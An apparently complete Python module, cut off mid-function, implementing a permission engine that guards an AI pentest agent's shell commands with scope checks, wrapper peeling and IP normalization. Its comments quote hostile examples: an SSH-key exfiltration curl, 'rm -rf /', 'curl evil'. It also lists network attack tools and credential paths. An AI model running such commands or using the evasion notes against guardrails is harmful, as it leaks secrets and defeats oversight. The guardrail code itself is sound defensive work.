"""Permission engine for AI guardrails."""
import fnmatch
import ipaddress
import os
import re
import shlex
import socket
import uuid
from dataclasses import dataclass, field
from functools import lru_cache
from typing import TYPE_CHECKING, Dict, List, Optional, Tuple, Union

if TYPE_CHECKING:
	from secator.ai.tools._dispatch import ActionContext

from secator.ai.encryption import PII_PATTERNS
from secator.scope import host_in_scope, as_scope_list

# URL pattern for target detection
URL_PATTERN = re.compile(r'https?://[^\s\'"]+')

# Code-hosting / PoC-source hosts are ALWAYS allowed as network targets, regardless of
# workspace scope (in_scope/out_of_scope) and regardless of scope_hard_deny: cloning a
# PoC/exploit from GitHub et al. is tooling, not a pentest target, so scope must never
# deny it. Matched host-based (exact or `*.suffix`) so both `git clone
# https://github.com/x/y` and a raw-file fetch pass. Extend as new hosts are needed.
ALWAYS_ALLOWED_HOSTS = (
	'github.com', '*.github.com',
	'raw.githubusercontent.com', 'codeload.github.com',
	'gist.github.com', 'objects.githubusercontent.com',
	'gitlab.com', '*.gitlab.com',
	'bitbucket.org', '*.bitbucket.org',
)


def _host_of(value: str) -> str:
	"""Bare host of a target value (strips scheme/port/path); '' if none.

	Thin alias of the single host-extraction helper in ``secator.scope`` so the
	guardrail and the scope matcher never diverge on what "the host" is.
	"""
	from secator.scope import target_host
	return target_host(value)


def _is_always_allowed_host(value: str) -> bool:
	"""True if the target's host is a code-hosting / PoC-source host (see ALWAYS_ALLOWED_HOSTS)."""
	host = _host_of(value)
	return bool(host) and any(fnmatch.fnmatch(host, pat) for pat in ALWAYS_ALLOWED_HOSTS)


_TRAILING_ALWAYS = '；;,\'">'
_TRAILING_CLOSERS = {')': '(', ']': '[', '}': '{'}


def _strip_trailing_delims(value: str) -> str:
	"""Strip trailing shell/sentence delimiters an extracted URL/target may carry — e.g. a
	config line ``proxy_pass http://127.0.0.1:8080;`` yields ``http://127.0.0.1:8080;``.

	A trailing ``)``/``]``/``}`` is stripped ONLY when unbalanced, so a legitimately
	bracketed URL (``.../Python_(programming_language)``) is preserved.
	"""
	out = value
	while out:
		c = out[-1]
		if c in _TRAILING_ALWAYS:
			out = out[:-1]
		elif c in _TRAILING_CLOSERS and out.count(c) > out.count(_TRAILING_CLOSERS[c]):
			out = out[:-1]
		else:
			break
	return out


def _is_loopback_target(value: str) -> bool:
	"""True when *value* (host, ``host:port``, ``[v6]:port`` or HTTP(S) URL) names a loopback host:
	``localhost`` or an address in ``127.0.0.0/8`` / ``::1``.

	Only the exact name ``localhost`` counts — ``*.localhost`` is resolved through DNS in a
	minimal container and may point anywhere. Anything unparseable is NOT loopback.
	"""
	from urllib.parse import urlparse
	v = _strip_trailing_delims((value or '').strip())
	if v.lower().startswith(('http://', 'https://')):
		try:
			host = urlparse(v).hostname
		except ValueError:
			return False
	else:
		canon = _canonical_authority(v)
		if not canon:
			return False
		if canon.startswith('['):
			host = canon[1:canon.index(']')]
		elif canon.count(':') == 1:
			host = canon.split(':', 1)[0]
		else:
			host = canon
	if not host:
		return False
	host = host.lower().rstrip('.')
	if host == 'localhost':
		return True
	try:
		return ipaddress.ip_address(host.split('%', 1)[0]).is_loopback
	except ValueError:
		return False


def _sandbox_has_private_loopback() -> bool:
	"""True when the isolated run_shell sandbox gets its own network namespace (Docker's default
	bridge, a named network, or ``none``), i.e. its loopback is not shared with the worker. Mirrors
	the ``--network`` value the sandbox is started with (``SECATOR_AI_SANDBOX_NETWORK``)."""
	net = os.environ.get("SECATOR_AI_SANDBOX_NETWORK", "").strip().lower()
	return not (net == "host" or net.startswith("container:"))


# Shell operators that chain commands
SHELL_OPERATORS = re.compile(r'\s*(?:&&|\|\||[;|])\s*')

# Read-type commands
READ_COMMANDS = frozenset({
	"cat", "grep", "head", "tail", "ls", "find", "jq", "wc", "less", "more", "file", "strings",
	"cd", "pwd", "diff", "git", "stat", "du", "df", "tree", "realpath", "readlink",
})

# Write-type commands
WRITE_COMMANDS = frozenset({"tee", "cp", "mv", "sed", "awk", "dd", "install", "mkdir", "touch", "chmod", "chown"})

# Execute-type commands
EXECUTE_COMMANDS = frozenset({"python", "python3", "bash", "sh", "node", "ruby", "perl", "gcc", "g++", "make", "go"})

# Download tools that write to a file via an OUTPUT FLAG — the flag's destination
# is a WRITE, not a read (else `deny write(/etc/*)` never fires). Focused set; residual
# write-vs-read gaps (dd of=, tar -f, cp/install dest, >() ) are tracked separately.
OUTPUT_FLAG_COMMANDS = {
	"curl": frozenset({"-o", "--output"}),
	"wget": frozenset({"-O", "--output-document"}),
}

# Network-upload tools that can READ a local file as the request body via a
# convention that does NOT look like a positional path — curl's `@file` / `field=@file`
# (used by -d/--data*/-F) and wget's `--post-file`. Left unhandled these escape the
# read rules entirely, so `curl --data-binary @/root/.ssh/id_rsa http://<in-scope>/`
# silently exfiltrates a key with no read-deny/ask. The referenced file is treated as
# a read so the read rules (`~/.ssh/*`, `/etc/shadow`, …) fire.
INPUT_FILE_COMMANDS = frozenset({"curl", "wget"})

# Exec-wrappers run a different inner command (`timeout 60 rm -rf /`) — peel the
# wrapper and check the INNER command, not the allow-listed wrapper name.
EXEC_WRAPPERS = frozenset({
	"timeout", "xargs", "env", "nice", "ionice", "nohup", "stdbuf",
	"setsid", "sudo", "doas", "watch", "time", "chroot", "unbuffer",
	# Laundering-vector wrappers
	"flock", "runuser", "su", "script", "proxychains", "proxychains4",
	"firejail", "torsocks", "torify", "unshare", "catchsegv", "chrt", "taskset",
})

# Per-wrapper arg grammar so the REAL command is located, not a lockfile/config/user.
# (opts_taking_a_value, positional_args_before_cmd, cmd_string_opts) — cmd_string_opts values
# (e.g. `-c 'curl evil'`) are re-parsed and peeled so the payload is checked, not skipped.
_EMPTY = frozenset()
_WRAPPER_ARG_GRAMMAR = {
	# env/xargs take value options BEFORE the inner command; without their grammar the peel
	# stops at the option operand (`env -u TOKEN rm`, `xargs -I {} rm`) and the inner-command
	# deny never fires. (env's VAR=val assignments are already handled by _is_wrapper_operand.)
	"env":          (frozenset({"-u", "--unset", "-C", "--chdir", "-S", "--split-string"}), 0, _EMPTY),
	"xargs":        (frozenset({"-I", "--replace", "-E", "--eof", "-n", "--max-args", "-P", "--max-procs", "-s", "--max-chars", "-L", "--max-lines", "-a", "--arg-file", "-d", "--delimiter"}), 0, _EMPTY),  # noqa: E501
	"flock":        (frozenset({"-w", "--timeout", "-E", "--conflict-exit-code"}), 1, frozenset({"-c", "--command"})),
	"runuser":      (frozenset({"-u", "--user", "-g", "--group", "-G", "--supp-group", "-s", "--shell"}), 0, frozenset({"-c", "--command"})),  # noqa: E501
	"su":           (frozenset({"-s", "--shell", "-g", "--group", "-G", "--supp-group"}), 1, frozenset({"-c", "--command"})),  # noqa: E501
	"script":       (_EMPTY, 0, frozenset({"-c", "--command"})),
	"proxychains":  (frozenset({"-f"}), 0, _EMPTY),
	"proxychains4": (frozenset({"-f"}), 0, _EMPTY),
	"sudo":         (frozenset({"-u", "--user", "-g", "--group", "-U", "-C", "-p", "-r", "-t", "-T"}), 0, _EMPTY),
}


def _exec_wrappers() -> frozenset:
	"""Built-in wrappers plus any ops-configured extras. Config EXTENDS the security baseline."""
	try:
		from secator.config import CONFIG
		extra = getattr(CONFIG.addons.ai, "exec_wrappers", None) or []
		extra = {str(w).strip() for w in extra if str(w).strip()}
		if extra:
			return EXEC_WRAPPERS | extra
	except Exception:
		pass
	return EXEC_WRAPPERS


def _split_cmd_string(s: str) -> List[str]:
	"""Best-effort tokenize a `-c '<cmd>'` payload so the nested command can be re-checked."""
	import shlex
	try:
		return shlex.split(s)
	except ValueError:
		return s.split()


def parse_rule(rule: str) -> Tuple[str, List[str]]:
	"""Parse a rule string like 'target(10.0.0.1,example.com)' into (type, patterns).

	Args:
		rule: Rule string in format 'type(value1,value2,...)'

	Returns:
		Tuple of (rule_type, list_of_patterns)
	"""
	match = re.match(r'^(\w+)\((.+)\)$', rule)
	if not match:
		return ("unknown", [rule])
	rule_type = match.group(1)
	values = [v.strip() for v in match.group(2).split(',')]
	return rule_type, values


_IP_INT_RE = re.compile(r'0[xX][0-9a-fA-F]+|0[oO][0-7]+|\d+')
_DOTTED_ODD_RE = re.compile(r'(?:0[xX][0-9a-fA-F]+|0[0-7]+|\d+)(?:\.(?:0[xX][0-9a-fA-F]+|0[0-7]+|\d+)){3}')
IPAddress = Union[ipaddress.IPv4Address, ipaddress.IPv6Address]


def _normalize_ip(candidate: str) -> Optional[IPAddress]:
	"""Normalize encoded IPs (decimal/hex/octal int, dotted-hex/octal, IPv6-mapped) to an ip_address.

	Returns None if the candidate is not an IP (e.g. a hostname) so callers fall back to literal matching.
	Hostnames are NOT resolved here (DNS rebinding is a documented residual).
	"""
	s = candidate.strip()
	if not s:
		return None
	if s.startswith('[') and s.endswith(']'):  # [::1] / [::ffff:1.2.3.4]
		s = s[1:-1]
	ip = None
	# Plain dotted-quad / standard IPv6 first (leaves normal targets untouched)
	try:
		ip = ipaddress.ip_address(s)
	except ValueError:
		# Integer form: decimal (2852039166), hex (0xA9FEA9FE), octal (0o...)
		if _IP_INT_RE.fullmatch(s):
			try:
				ip = ipaddress.ip_address(int(s, 0) if s[:2].lower() in ('0x', '0o') else int(s))
			except (ValueError, ipaddress.AddressValueError):
				return None
		# Dotted octets with hex/octal parts (0xA9.0xFE.0xA9.0xFE, 0251.0376.0251.0376)
		elif _DOTTED_ODD_RE.fullmatch(s):
			try:
				octets = [int(p, 0) if p[:2].lower() == '0x' else int(p, 8) if p.startswith('0') and len(p) > 1 else int(p)
						  for p in s.split('.')]
				if all(0 <= o <= 255 for o in octets):
					ip = ipaddress.ip_address('.'.join(str(o) for o in octets))
			except (ValueError, ipaddress.AddressValueError):
				return None
	if ip is None:
		return None
	# Collapse IPv6-mapped/compatible IPv4 (::ffff:169.254.169.254) down to the v4 address
	if isinstance(ip, ipaddress.IPv6Address) and ip.ipv4_mapped is not None:
		ip = ip.ipv4_mapped
	return ip


def _ip_in_pattern(ip: IPAddress, pattern: str) -> Optional[bool]:
	"""True/False if `pattern` is an IP/CIDR literal, else None (pattern isn't an address rule)."""
	try:
		net = ipaddress.ip_network(pattern, strict=False)
	except ValueError:
		return None
	return ip.version == net.version and ip in net


def match_rule(value: str, patterns: List[str]) -> bool:
	"""Check if a value matches any of the given patterns.

	Supports:
	- Exact match
	- Wildcard '*' (matches everything)
	- Glob patterns (fnmatch)
	- {port} variable (matches :\\d+)
	- Basename matching for path-like values (e.g. '.env' matches '/home/user/.env')
	- IP/CIDR patterns are matched by normalized address (encoded IPs are canonicalized first)

	Args:
		value: The value to check
		patterns: List of patterns to match against

	Returns:
		True if value matches any pattern
	"""
	# Normalize encoded IPs before deny/allow match so alternate encodings can't evade IP rules
	norm_ip = _normalize_ip(value)
	canon = str(norm_ip) if norm_ip is not None else None
	for pattern in patterns:
		if pattern == "*" or pattern == value:
			# Literal equality first: an approved `[::1]:445` must match itself even
			# though fnmatch reads its brackets as a character class.
			return True
		if norm_ip is not None:
			in_pat = _ip_in_pattern(norm_ip, pattern)
			if in_pat is not None:
				if in_pat:
					return True
				continue  # IP/CIDR pattern that doesn't contain this address — no string fallback
			# Non-address pattern (glob/{port}): also test the canonical dotted form
			if canon != value and fnmatch.fnmatch(canon, pattern):
				return True
		if "{port}" in pattern:
			regex_pattern = re.escape(pattern).replace(r"\{port\}", r"\d+")
			if re.fullmatch(regex_pattern, value):
				return True
			continue
		if fnmatch.fnmatch(value, pattern):
			return True
		# For path patterns ending with /*, also match the base dir and any nested subpath
		# e.g. pattern "/home/user/dir/*" should match "/home/user/dir" and "/home/user/dir/sub/file.py"
		if pattern.endswith('/*') and '/' in value:
			prefix = pattern[:-2]  # "/home/user/dir"
			if value == prefix or value.startswith(prefix + '/'):
				return True
		# For path-like values, also try matching against basename
		if '/' in value and '/' not in pattern:
			basename = value.rsplit('/', 1)[-1]
			if fnmatch.fnmatch(basename, pattern):
				return True
	return False


def _is_file_path(value: str) -> bool:
	"""Check if a value looks like a file path rather than a network target.

	Uses explicit path prefixes and filesystem existence checks.
	"""
	# URLs are not file paths
	if value.startswith(('http://', 'https://', 'ftp://')):
		return False
	# Explicit path prefixes are always file paths
	if value.startswith(('/', '~/', './', '../')):
		return True
	# Check if file or parent dir exists on disk (handles both bare filenames and relative paths with /)
	from pathlib import Path
	try:
		p = Path(value)
		if p.exists() or ('/' in value and p.parent.exists()):
			return True
	except (OSError, ValueError):
		pass
	return False


_CIDR_RE = re.compile(r'^\d{1,3}(?:\.\d{1,3}){3}/\d{1,2}$')
# nmap/masscan-style target-list file flags: the real targets live in a file we
# can't read at guardrail time, so scope can't be confirmed → fail closed (ask).
_TARGET_FILE_RE = re.compile(r'(?:^|\s)(?:-iL|--target-file)(?:=|\s)')
# A host given as a shell expansion (`$u`, `${u}`, `$(cmd)`, backticks) is only known at
# run time → fail closed. Positional params (`sh -c 'curl "$0"' host`) are scanned already.
_SHELL_EXPANSION_RE = re.compile(r'`|\$[^0-9@*#]')
_EXPANSION_MARKER = '<unverified target '


def _is_network_target(value: str) -> bool:
	"""Check if a value looks like a valid network target (IP, hostname, URL, CIDR).

	Filters out descriptive strings that aren't actual targets.
	"""
	# Reuse the shipped classifier (same detection the in_scope/out_of_scope options
	# use) instead of a parallel regex set. resolve=False keeps it pure (no DNS).
	from secator.utils import classify_target, NETWORK_TYPES
	if ' ' in value.strip():
		return False
	# For extracting targets from a shell command, require a structural marker
	# ('.', ':', '/') — otherwise a bare token like a timeout arg '60' (a decimal-
	# encoded IP to the classifier) or a command name ('curl', a single-label host)
	# would be mistaken for a target. IP/CIDR/URL/host:port/FQDN all carry a marker.
	if not any(ch in value for ch in './:'):
		return False
	return classify_target(value, resolve=False).type in NETWORK_TYPES


@lru_cache(maxsize=256)
def _resolves(hostname: str) -> bool:
	"""Check if a hostname resolves via DNS. Results are cached."""
	try:
		socket.gethostbyname(hostname)
		return True
	except socket.gaierror:
		return False


# File/source/doc/data extensions that look like a host (``name.ext``) and even "resolve"
# — many extensions double as real TLDs with parked/wildcard DNS (``.md`` Moldova, ``.sh``
# Saint Helena, ``.zip``/``.mov`` gTLDs), so a token like ``README.md`` passes the classifier
# AND ``gethostbyname`` returns a parking IP. DNS can't tell these apart; filter by extension.
_NON_TARGET_EXTS = (
	# source
	'.py', '.sh', '.js', '.mjs', '.cjs', '.ts', '.tsx', '.jsx', '.vue', '.go', '.rs', '.rb',
	'.php', '.java', '.kt', '.c', '.cc', '.cpp', '.h', '.hpp', '.cs', '.swift', '.lua', '.pl',
	'.r', '.scala', '.clj', '.ex', '.exs', '.dart',
	# markup / docs / config / data
	'.txt', '.md', '.rst', '.json', '.jsonl', '.yaml', '.yml', '.xml', '.csv', '.tsv', '.log',
	'.conf', '.cfg', '.ini', '.toml', '.env', '.lock', '.sql', '.html', '.htm', '.css', '.scss',
	'.less', '.properties', '.gradle', '.bat', '.ps1', '.ipynb',
	# archives / media / binaries
	'.zip', '.tar', '.gz', '.tgz', '.bz2', '.xz', '.7z', '.rar', '.jar', '.war', '.pdf', '.png',
	'.jpg', '.jpeg', '.gif', '.svg', '.ico', '.webp', '.mp4', '.mov', '.woff', '.woff2', '.ttf',
	'.map', '.min', '.bak', '.tmp', '.swp', '.pyc', '.class', '.so', '.dll', '.bin', '.dat',
)

# Code member-access tokens (``Date.now``, ``Math.random``, ``JSON.parse``, ``Buffer.from``):
# a Capitalized identifier dotted into a lower-case method. These classify as "host" and can
# resolve (``.now`` is a real TLD), so DNS can't reject them — a security target is never a
# ``PascalCase.method`` token, so drop them structurally.
_CODE_MEMBER_RE = re.compile(r'^[A-Z][A-Za-z0-9]*\.[a-z][A-Za-z0-9_]*$')

# Commands that actually reach out over the network. For these, a ``name.ext`` /
# ``Name.method`` argument must STILL go through the target-scope check — skipping it by
# extension/pattern would let ``curl example.zip`` or ``nmap Example.com`` run un-scoped.
# The file/code skips below are therefore applied ONLY for non-network commands, where such
# an argument is a file/code token (``cat README.md``, ``grep Date.now app.js``), not a host.
_NETWORK_CMDS = frozenset({
	'curl', 'wget', 'nc', 'ncat', 'netcat', 'socat', 'telnet', 'ftp', 'tftp', 'ssh', 'scp',
	'sftp', 'rsync', 'ping', 'ping6', 'traceroute', 'traceroute', 'mtr', 'dig', 'host',
	'nslookup', 'whois', 'nmap', 'masscan', 'rustscan', 'zmap', 'httpx', 'httprobe', 'nuclei',
	'nikto', 'sqlmap', 'gobuster', 'feroxbuster', 'ffuf', 'dirb', 'dirsearch', 'wfuzz', 'hydra',
	'medusa', 'wpscan', 'amass', 'subfinder', 'openssl', 'redis-cli', 'mysql', 'psql', 'mongosh',
	'smbclient', 'crackmapexec', 'nxc', 'impacket-smbclient', 'evil-winrm', 'kubectl', 'aws',
	'rpcclient', 'smbmap', 'smbget', 'smbcacls', 'nmblookup', 'enum4linux', 'enum4linux-ng',
})

# SMB / Windows-share tools: for these a ``//host/share`` argument is a UNC share, never a
# local path. Everywhere else ``//x/y`` is a POSIX path (``rsync //etc/shadow host:``,
# ``scp //root/.ssh/id_rsa host:``), so it stays subject to the path rules.
_UNC_CMDS = frozenset({
	'smbclient', 'impacket-smbclient', 'rpcclient', 'smbmap', 'smbget', 'smbcacls', 'nmblookup',
	'enum4linux', 'enum4linux-ng', 'crackmapexec', 'nxc', 'mount.cifs',
})

# Host label shape (RFC 1123-ish, plus '_' seen in NetBIOS/AD names). Used only for the
# structurally-unambiguous forms below (UNC, scheme://, user@host), where the prefix itself
# marks the token as a host — so single-label names like `localhost` / `fileserver` count.
_HOST_LABEL_RE = re.compile(r'^(?=.{1,253}$)[A-Za-z0-9_](?:[A-Za-z0-9_-]*[A-Za-z0-9_])?(?:\.[A-Za-z0-9_-]+)*\.?$')
_SCHEME_RE = re.compile(r'^([A-Za-z][A-Za-z0-9+.-]*)://')


def _canonical_authority(authority: str) -> Optional[str]:
	"""Canonical ``host``/``host:port``/``[v6]``/``[v6]:port`` of a URL/UNC authority, else None.

	Userinfo (``user:pass@``) is dropped. A bare IPv6 literal (``::1``) is kept bare.
	"""
	authority = authority.rsplit('@', 1)[-1]
	if not authority:
		return None
	if authority.startswith('['):
		end = authority.find(']')
		if end == -1:
			return None
		inner, rest = authority[1:end], authority[end + 1:]
		try:
			ipaddress.IPv6Address(inner.split('%', 1)[0])
		except ValueError:
			return None
		if rest and not re.fullmatch(r':\d{1,5}', rest):
			return None
		return f'[{inner}]{rest}'
	if authority.count(':') > 1:  # bare IPv6 literal
		try:
			ipaddress.IPv6Address(authority.split('%', 1)[0])
			return authority
		except ValueError:
			return None
	host, sep, port = authority.partition(':')
	if sep and not re.fullmatch(r'\d{1,5}', port):
		return None
	if not _HOST_LABEL_RE.match(host):
		return None
	# DNS names are case-insensitive and a trailing dot only marks them fully qualified:
	# `smb://EXAMPLE.COM.` is the same target as an approved `example.com`.
	host = host.rstrip('.').lower()
	if not host:
		return None
	return f'{host}{sep}{port}'


def _authority_form_host(value: str) -> Optional[str]:
	"""Host of a UNC / non-HTTP ``scheme://`` token, or None if ``value`` is not one.

	``//host``, ``//host/share``, ``\\\\host\\share``, ``smb://user@host:445/share`` all
	yield the canonical authority (``host`` / ``host:445``). HTTP(S) URLs are NOT handled
	here — they keep their own URL handling (path-scoped rules, host/port split). Returns
	'' for an authority-form token with no valid host (``file:///etc/passwd``).
	"""
	v = value.strip()
	if v.startswith('\\\\'):
		# Collapse backslash runs: an unquoted `\\\\host\\share` reaches us still shell-escaped.
		rest = re.sub(r'\\+', '/', v.lstrip('\\'))
	elif v.startswith('//') and not v.startswith('///'):
		rest = v[2:]
	else:
		m = _SCHEME_RE.match(v)
		if not m or m.group(1).lower() in ('http', 'https'):
			return None
		rest = v[m.end():]
	authority = re.split(r'[/?#]', rest, maxsplit=1)[0]
	return _canonical_authority(authority) or ''


def normalize_target(value: str) -> str:
	"""THE canonical form of a target value — shared by extraction, the approval prompt,
	the rules built from the user's choice, and the permission check, so the value a
	user approves is byte-for-byte the value that is later checked.

	UNC (``//host/share``, ``\\\\host\\share``) and non-HTTP scheme URLs
	(``smb://host/share``) collapse to their ``host[:port]``. Everything else (hosts,
	IPs, ``host:port``, HTTP(S) URLs, CIDRs) is returned stripped but otherwise unchanged.
	"""
	v = (value or '').strip()
	host = _authority_form_host(v)
	return host if host else v


def _is_ip_literal(value: str) -> bool:
	"""True for an IPv4/IPv6 literal, optionally bracketed and/or with a ``:port``."""
	v = value
	if v.startswith('['):
		v = v[1:].split(']', 1)[0]
	elif v.count(':') == 1:
		v = v.split(':', 1)[0]
	try:
		ipaddress.ip_address(v.split('%', 1)[0])
		return True
	except ValueError:
		return False


def _authority_check_values(value: str) -> List[str]:
	"""Extra values a ``host`` / ``host:port`` / ``[v6]:port`` target is also checked as.

	The canonical spelling (lowercase, no trailing dot: ``EXAMPLE.COM.:443`` ->
	``example.com:443``) and, when a port is present, the bare host, so a rule on a host
	covers every spelling and port of it (and a deny on it wins). A bare IPv6 literal
	stays whole. Values that are not an authority (URLs, paths, CIDRs) yield nothing.
	"""
	canon = _canonical_authority(value)
	if not canon:
		return []
	extra = [canon]
	if canon.startswith('['):
		extra.append(canon[:canon.index(']') + 1])
	elif canon.count(':') == 1:
		extra.append(canon.split(':', 1)[0])
	return [v for v in dict.fromkeys(extra) if v != value]


def _is_slash_unc(arg: str) -> bool:
	"""True for a ``//x...`` token: a UNC share to SMB tools, a POSIX path to everything else."""
	v = arg.strip()
	return v.startswith('//') and not v.startswith('///')


def _structural_target(arg: str, is_network_cmd: bool, cmd_base: str = '') -> Optional[str]:
	"""Target carried by a UNC / non-HTTP scheme argument, or None.

	For a network command (smbclient, ssh, ...) any valid host counts, single-label
	included (``smbclient -L //localhost``). For other commands only an unambiguous
	network host does (an IP, ``localhost``, or a dotted name), so ``cat //etc/passwd``
	stays a path. A ``//x`` token is a UNC share only for SMB tools (``_UNC_CMDS``); for
	any other command it gets the unambiguous-host rule too, so ``rsync //etc/shadow``
	yields no ``etc`` target. See ``_is_path_free_target`` for the path side.
	"""
	host = _authority_form_host(arg)
	if not host:
		return None
	if is_network_cmd and (cmd_base in _UNC_CMDS or not _is_slash_unc(arg)):
		return host
	bare = _host_of(host) or host
	if _is_ip_literal(host) or bare.lower() == 'localhost' or '.' in bare.strip('.'):
		return host
	return None


def _is_path_free_target(arg: str, cmd_base: str) -> bool:
	"""True when ``arg`` is a target and can never be a local path, so path detection skips it.

	Backslash UNC and ``scheme://`` forms are never paths. A ``//x/y`` token is a UNC share
	(not a path) only for SMB tools; for every other command it is still checked as a path
	(the kernel reads ``//etc/shadow`` as ``/etc/shadow``), even when it also names a host.
	"""
	if not _structural_target(arg, cmd_base in _NETWORK_CMDS, cmd_base):
		return False
	return cmd_base in _UNC_CMDS or not _is_slash_unc(arg)


def _cmd_basename(cmd: str) -> str:
	"""Last path segment of a command token, lowercased (``/usr/bin/curl`` -> ``curl``)."""
	return cmd.rsplit('/', 1)[-1].lower()


_CONTAINER_CLIS = ('docker', 'podman')
# Sub-commands that run a user-chosen command inside a container (`docker run IMG CMD...`,
# `docker exec CTR CMD...`, `docker compose run SVC CMD...`). Everything else
# (pull/build/compose up/ps/...) runs no such command, so it has no target to scope-check:
# image names and registry hosts (docker.io, ghcr.io, ...) are infrastructure, not targets.
_CONTAINER_RUN_SUBCMDS = ('run', 'create', 'exec')
# Words that introduce a sub-command group (`docker container run`, `docker compose run`).
_CONTAINER_GROUPS = ('container', 'compose')
# Global (pre-sub-command) docker/podman/compose options that take a value.
_CONTAINER_GLOBAL_VALUE_FLAGS = frozenset((
	'-H', '--host', '--url', '-c', '--context', '--connection', '--config', '-l', '--log-level',
	'--tlscacert', '--tlscert', '--tlskey', '--identity', '--root', '--runroot', '--storage-driver',
	'--storage-opt', '--cgroup-manager', '--events-backend', '--network-cmd-path', '--tmpdir',
	'--module', '--ssh', '--remote-host', '-f', '--file', '-p', '--project-name',
	'--project-directory', '--env-file', '--profile', '--parallel', '--progress', '--ansi',
))
# Global options naming a remote daemon: the daemon host is reached, so it is a target.
_CONTAINER_DAEMON_FLAGS = ('-H', '--host', '--url', '--remote-host')
# run/create/exec options that take a value. Any other option is treated as a boolean, so
# the next token is read as the image: an unknown value option then leaves its value in the
# command slot, which is still scope-checked (fail closed) rather than hidden.
_CONTAINER_VALUE_FLAGS = frozenset((
	'-a', '--attach', '--add-host', '--annotation', '--arch', '--blkio-weight', '--blkio-weight-device',
	'--cap-add', '--cap-drop', '--cgroup-parent', '--cgroupns', '--cgroups', '--cidfile', '-c', '--cpu-shares',
	'--cpu-period', '--cpu-quota', '--cpu-rt-period', '--cpu-rt-runtime', '--cpus', '--cpuset-cpus',
	'--cpuset-mems', '--detach-keys', '--device', '--device-cgroup-rule', '--device-read-bps',
	'--device-read-iops', '--device-write-bps', '--device-write-iops', '--dns', '--dns-option',
	'--dns-search', '--domainname', '--entrypoint', '-e', '--env', '--env-file', '--expose', '--gidmap',
	'--gpus', '--group-add', '--health-cmd', '--health-interval', '--health-retries',
	'--health-start-period', '--health-start-interval', '--health-timeout', '-h', '--hostname',
	'--hostuser', '--index', '--init-path', '--ip', '--ip6', '--ipc', '--isolation', '--kernel-memory',
	'-l', '--label', '--label-file', '--link', '--link-local-ip', '--log-driver', '--log-opt',
	'--mac-address', '-m', '--memory', '--memory-reservation', '--memory-swap', '--memory-swappiness',
	'--mount', '--name', '--net', '--network', '--network-alias', '--oom-score-adj', '--os', '--pid',
	'--pidfile', '--pids-limit', '--platform', '--pod', '-p', '--publish', '--pull', '--requires',
	'--restart', '--runtime', '--sdnotify', '--seccomp-policy', '--secret', '--security-opt',
	'--shm-size', '--stop-signal', '--stop-timeout', '--storage-opt', '--subgidname', '--subuidname',
	'--sysctl', '--systemd', '--timeout', '--tmpfs', '--tz', '--uidmap', '--ulimit', '--umask', '-u',
	'--user', '--userns', '--uts', '--variant', '-v', '--volume', '--volume-driver', '--volumes-from',
	'-w', '--workdir',
))
_CONTAINER_PUBLISH_FLAGS = ('-p', '--publish')
_SHELLS = ('sh', 'bash', 'ash', 'dash', 'zsh')
_SHELL_META_RE = re.compile(r'[;&|$`()<>\n]')
_ENV_ASSIGN_RE = re.compile(r'^[A-Za-z_][A-Za-z0-9_]*=')


def _split_container_opt(tok: str, nxt: Optional[str]) -> Tuple[str, Optional[str], bool]:
	"""Parse one run/create/exec option -> (flag, value, consumes_next_token)."""
	if tok.startswith('--'):
		flag, eq, value = tok.partition('=')
		if eq:
			return flag, value, False
		return (flag, nxt, True) if flag in _CONTAINER_VALUE_FLAGS else (flag, None, False)
	# Short options: `-it`, `-p 80:80`, glued `-p8080:80` / `-u0`, combined `-itp 80:80`.
	for j, ch in enumerate(tok[1:], start=1):
		flag = '-' + ch
		if flag in _CONTAINER_VALUE_FLAGS:
			glued = tok[j + 1:]
			return (flag, glued, False) if glued else (flag, nxt, True)
	return tok, None, False


def _parse_container_cmd(args: List[str]) -> Tuple[List[str], List[str], List[str]]:
	"""Split a ``docker``/``podman`` invocation into (inner command, local tokens, daemon hosts).

	``docker [GLOBAL] run [OPTS] IMAGE CMD...`` / ``exec [OPTS] CONTAINER CMD...`` /
	``compose run [OPTS] SERVICE CMD...``: the inner command is ``CMD...`` (prefixed by
	``--entrypoint`` when given). The local tokens are the image / container / service name
	and the ``-p``/``--publish`` values (``127.0.0.1:8080:80``): they name or bind local lab
	resources and are never targets. A sub-command that runs no command (``pull``,
	``compose up``, ``build``, ...) has no inner command and all its tokens are local.
	Daemon hosts are the values of ``-H``/``--host``-style global options.
	"""
	rest = list(args[1:])
	daemons = []
	i = 0
	while i < len(rest):
		tok = rest[i]
		if tok.startswith('-'):
			flag, eq, value = tok.partition('=')
			if not eq and flag in _CONTAINER_GLOBAL_VALUE_FLAGS:
				value = rest[i + 1] if i + 1 < len(rest) else ''
				i += 1
			if flag in _CONTAINER_DAEMON_FLAGS and value:
				daemons.append(value)
			i += 1
			continue
		if tok in _CONTAINER_GROUPS:
			i += 1
			continue
		break
	if i >= len(rest) or rest[i] not in _CONTAINER_RUN_SUBCMDS:
		return [], rest[i:], daemons  # pull/build/compose up/...: images and registries are infra
	is_exec = rest[i] == 'exec'
	rest = rest[i + 1:]
	local = []
	entrypoint = []
	latest = False  # `podman exec -l/--latest CMD`: no container name before the command
	i = 0
	while i < len(rest):
		tok = rest[i]
		if tok == '--':
			i += 1
			break
		if not tok.startswith('-') or tok == '-':
			break
		if is_exec and tok in ('-l', '--latest'):
			latest = True
			i += 1
			continue
		flag, value, consumes = _split_container_opt(tok, rest[i + 1] if i + 1 < len(rest) else None)
		if flag in _CONTAINER_PUBLISH_FLAGS and value:
			local.append(value)
		elif flag == '--entrypoint' and value:
			entrypoint = [value]  # `--entrypoint curl IMG https://x` runs `curl https://x`
		i += 2 if consumes else 1
	if latest:
		return entrypoint + rest[i:], local, daemons
	if i < len(rest):
		local.append(rest[i])  # the image / container / service name
	return entrypoint + rest[i + 1:], local, daemons


def _container_targets(args: List[str]) -> List[str]:
	"""Targets reached by a ``docker``/``podman`` invocation: the command it runs in the
	container (which shares the host's network reach) and any remote daemon host.

	``env [VAR=x]`` wrappers are skipped and ``sh -c 'SCRIPT' [ARGS]`` (also ``-lc``, ``-ec``)
	is unwrapped so the script itself is parsed, on top of the plain argument check.
	"""
	inner, _, daemons = _parse_container_cmd(args)
	targets = []
	commands = ['curl ' + shlex.quote(d) for d in daemons] + ([shlex.join(inner)] if inner else [])
	for cmd in commands:
		targets.extend(t for t in extract_command_targets(cmd) if t not in targets)
	while inner and (_cmd_basename(inner[0]) == 'env' or _ENV_ASSIGN_RE.match(inner[0])):
		inner = inner[1:]
	if inner and _cmd_basename(inner[0]) in _SHELLS:
		for j, tok in enumerate(inner[1:-1], start=1):
			if re.fullmatch(r'-[a-z]*c[a-z]*', tok):
